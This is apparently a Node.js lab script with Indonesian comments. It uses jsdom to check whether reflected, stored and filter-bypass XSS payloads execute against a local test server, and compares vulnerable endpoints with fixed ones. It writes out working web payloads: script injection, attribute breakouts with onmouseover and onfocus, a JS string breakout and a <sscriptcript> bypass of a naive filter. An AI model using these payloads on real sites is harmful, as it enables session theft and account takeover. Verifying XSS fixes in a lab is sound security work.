// L11 — Verifier eksekusi XSS dengan jsdom (Node).
// Mengambil HTML hasil refleksi dari lab lokal, memuatnya di JSDOM dengan
// runScripts:"dangerously", lalu memeriksa marker window.__x.
// Untuk payload atribut: dispatch event yang relevan (mouseover / focus)
// seperti yang dilakukan korban sungguhan.
// Keterbatasan jujur: jsdom TIDAK memicu onerror/onload berbasis resource
// (img/svg) — payload berbasis event-handler itu dibuktikan lewat dispatch
// event pada konteks atribut, dan lewat <script> pada konteks HTML.
const { JSDOM } = require("jsdom");

async function runCase(label, html, interact) {
  const dom = new JSDOM(html, { runScripts: "dangerously", url: "http://127.0.0.1:18093/" });
  await new Promise((r) => setTimeout(r, 150));
  if (interact) interact(dom.window);
  await new Promise((r) => setTimeout(r, 150));
  const x = dom.window.__x;
  console.log(`[${x !== undefined ? "EXECUTED" : "blocked  "}] ${label} -> __x=${x}`);
  return x;
}

async function main() {
  const base = "http://127.0.0.1:18093";
  const get = async (p) => (await fetch(base + p)).text();

  console.log("== RONDE 1: reflected 3 konteks (vuln) ==");
  await runCase("HTML <script>window.__x=1</script>",
    await get("/search?q=" + encodeURIComponent("<script>window.__x=1</script>")));
  await runCase("ATTR \" onmouseover (dispatch mouseover)",
    await get("/attr?name=" + encodeURIComponent('" onmouseover="window.__x=5')),
    (w) => w.document.querySelector("input").dispatchEvent(new w.MouseEvent("mouseover")));
  await runCase("ATTR \" autofocus onfocus (focus())",
    await get("/attr?name=" + encodeURIComponent('" autofocus onfocus="window.__x=6')),
    (w) => w.document.querySelector("input").focus());
  await runCase("JS ';window.__x=7;//",
    await get("/js?name=" + encodeURIComponent("';window.__x=7;//")));

  console.log("== RONDE 1: varian FIXED (harus blocked semua) ==");
  await runCase("FIXED HTML", await get("/fixed/search?q=" + encodeURIComponent("<script>window.__x=1</script>")));
  await runCase("FIXED ATTR", await get("/fixed/attr?name=" + encodeURIComponent('" onmouseover="window.__x=5')),
    (w) => w.document.querySelector("input").dispatchEvent(new w.MouseEvent("mouseover")));
  await runCase("FIXED JS", await get("/fixed/js?name=" + encodeURIComponent("';window.__x=7;//")));

  console.log("== RONDE 2: stored — komentar dieksekusi di tampilan admin ==");
  await fetch(base + "/board", { method: "POST", headers: { "Content-Type": "application/x-www-form-urlencoded" },
    body: "comment=" + encodeURIComponent("<script>window.__x=9</script>") });
  await fetch(base + "/board", { method: "POST", headers: { "Content-Type": "application/x-www-form-urlencoded" },
    body: "comment=" + encodeURIComponent("komentar biasa dari alice") });
  await runCase("STORED di /board?as=admin", await get("/board?as=admin"));
  await runCase("STORED di /board?as=alice (korban kedua juga kena)", await get("/board?as=alice"));

  console.log("== RONDE 3: filter-bypass — payload gagal vs berhasil ==");
  // Filter naive "hapus substring 'script' (global)" di sisi server.
  // KOREKSI ATAS DRAF AWAL: payload klasik yang benar adalah <sscriptcript> —
  // draf pertama memakai <scr<script>ipt>, yang setelah strip justru menjadi
  // <scr<>ipt> (TERBUKTI di run sebelumnya: blocked). <sscriptcript> setelah
  // strip "script" menjadi <script>: <s + script + cript> -> <s + cript>.
  const rawPayload = "<sscriptcript>window.__x=11</sscriptcript>";
  const afterNaiveFilter = rawPayload.replaceAll("script", "");
  console.log("  filter naive: " + rawPayload + "  ->  " + afterNaiveFilter);
  await runCase("FILTER-BYPASS hasil filter naive (harus EXECUTED)", afterNaiveFilter);
  await runCase("NEGATIF: teks biasa 'alert(1)' tanpa konteks eksekusi",
    await get("/search?q=" + encodeURIComponent("alert(1)")));
  console.log("== selesai ==");
}
main();
